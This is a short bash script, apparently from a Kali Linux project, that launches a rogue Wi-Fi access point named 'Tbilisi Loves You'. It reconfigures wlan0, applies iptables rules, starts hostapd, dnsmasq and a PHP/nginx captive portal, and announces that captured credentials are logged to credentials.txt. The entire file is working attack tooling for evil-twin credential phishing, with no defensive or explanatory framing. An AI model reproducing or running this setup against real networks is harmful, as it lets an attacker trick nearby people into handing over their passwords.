#!/bin/bash
echo "[*] Starting rogue AP 'Tbilisi Loves You'..."

systemctl stop NetworkManager

ip link set wlan0 down
ip addr flush dev wlan0
ip addr add 10.0.0.1/24 dev wlan0
ip link set wlan0 up

bash /home/kali/Desktop/CyberSec/rogue-ap-captive-portal/iptables.sh

hostapd /home/kali/Desktop/CyberSec/rogue-ap-captive-portal/hostapd.conf -B

dnsmasq -C /home/kali/Desktop/CyberSec/rogue-ap-captive-portal/dnsmasq.conf

systemctl restart php8.4-fpm
systemctl restart nginx

echo "[+] Rogue AP LIVE — SSID: Tbilisi Loves You"
echo "[+] Logging to: credentials.txt"
